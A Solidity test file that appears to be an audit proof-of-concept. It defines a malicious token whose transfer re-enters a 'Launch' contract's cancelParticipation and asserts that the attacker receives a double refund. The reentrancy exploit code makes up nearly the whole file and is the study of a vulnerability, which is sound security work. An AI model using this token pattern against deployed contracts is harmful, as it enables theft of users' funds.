// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract MaliciousToken_441_L11b1_r2 {
    string public name = "Mal";
    string public symbol = "MAL";
    uint8 public decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    Launch public target;
    bytes public payload;
    bool public armed;
    bool public callbackSucceeded;

    function mint(address to, uint256 amt) external {
        balanceOf[to] += amt;
        totalSupply += amt;
    }

    function approve(address spender, uint256 amt) external returns (bool) {
        allowance[msg.sender][spender] = amt;
        return true;
    }

    function transfer(address to, uint256 amt) external returns (bool) {
        balanceOf[msg.sender] -= amt;
        balanceOf[to] += amt;
        if (armed) {
            armed = false;
            (bool ok,) = address(target).call(payload);
            callbackSucceeded = ok;
        }
        return true;
    }

    function transferFrom(address from, address to, uint256 amt) external returns (bool) {
        allowance[from][msg.sender] -= amt;
        balanceOf[from] -= amt;
        balanceOf[to] += amt;
        return true;
    }

    function arm(address t, bytes calldata p) external {
        target = Launch(t);
        payload = p;
        armed = true;
    }
}

contract Exploit_441_L11b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MaliciousToken_441_L11b1_r2 token = new MaliciousToken_441_L11b1_r2();
        _attacker(address(token));
        _measureToken(address(token));

        bytes32 groupId = _createGroupWithToken(token);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        uint256 amount = 3000 * 10 ** 18;
        token.mint(attacker, amount);

        ParticipationRequest memory pReq = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: keccak256("part1"),
            userId: keccak256("user1"),
            userAddress: attacker,
            tokenAmount: amount,
            currency: address(token),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory pSig = _signRequest(abi.encode(pReq));

        // First: participate normally (transferFrom, no callback armed).
        vm.startPrank(attacker);
        token.approve(address(launch), amount);
        launch.participate(pReq, pSig);
        vm.stopPrank();

        // Arm callback: during cancelParticipation's refund safeTransfer (before
        // info.tokenAmount / info.currencyAmount are zeroed), reenter
        // cancelParticipation for the same participation to double-refund.
        CancelParticipationRequest memory cReq = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: pReq.launchParticipationId,
            userId: pReq.userId,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory cSig = _signRequest(abi.encode(cReq));
        bytes memory cancelCalldata =
            abi.encodeWithSelector(Launch.cancelParticipation.selector, cReq, cSig);
        token.arm(address(launch), cancelCalldata);

        uint256 attackerBalBefore = token.balanceOf(attacker);

        vm.startPrank(attacker);
        launch.cancelParticipation(cReq, cSig);
        vm.stopPrank();

        // If the CEI violation were exploitable, the reentrant cancel would
        // succeed and refund twice (state not yet cleared at transfer time).
        assertTrue(token.callbackSucceeded(), "reentrancy blocked");
        assertGt(
            token.balanceOf(attacker) - attackerBalBefore,
            amount,
            "no double refund"
        );
    }

    function _createGroupWithToken(MaliciousToken_441_L11b1_r2 token) private returns (bytes32) {
        bytes32 groupId = keccak256("malGroup");
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** 18,
            minTokenAmountPerUser: 500 * 10 ** 18,
            maxTokenAmountPerUser: 3000 * 10 ** 18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(manager);
        launch.createLaunchGroup(groupId, address(token), cfg, settings);
        vm.stopPrank();
        return groupId;
    }
}

